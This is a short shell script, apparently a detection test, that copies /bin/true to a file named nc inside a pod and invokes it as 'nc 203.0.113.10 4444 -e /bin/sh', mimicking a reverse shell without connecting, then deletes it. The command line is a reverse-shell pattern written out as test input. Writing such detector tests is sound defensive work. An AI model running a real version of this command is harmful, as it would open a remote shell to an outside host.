#!/bin/sh
# A copy of true named nc, with -e as the third argument.
. "$(dirname "$0")/lib.sh"
in_pod 'cp /bin/true /usr/local/bin/nc && /usr/local/bin/nc 203.0.113.10 4444 -e /bin/sh; r=$?; rm -f /usr/local/bin/nc; exit $r'
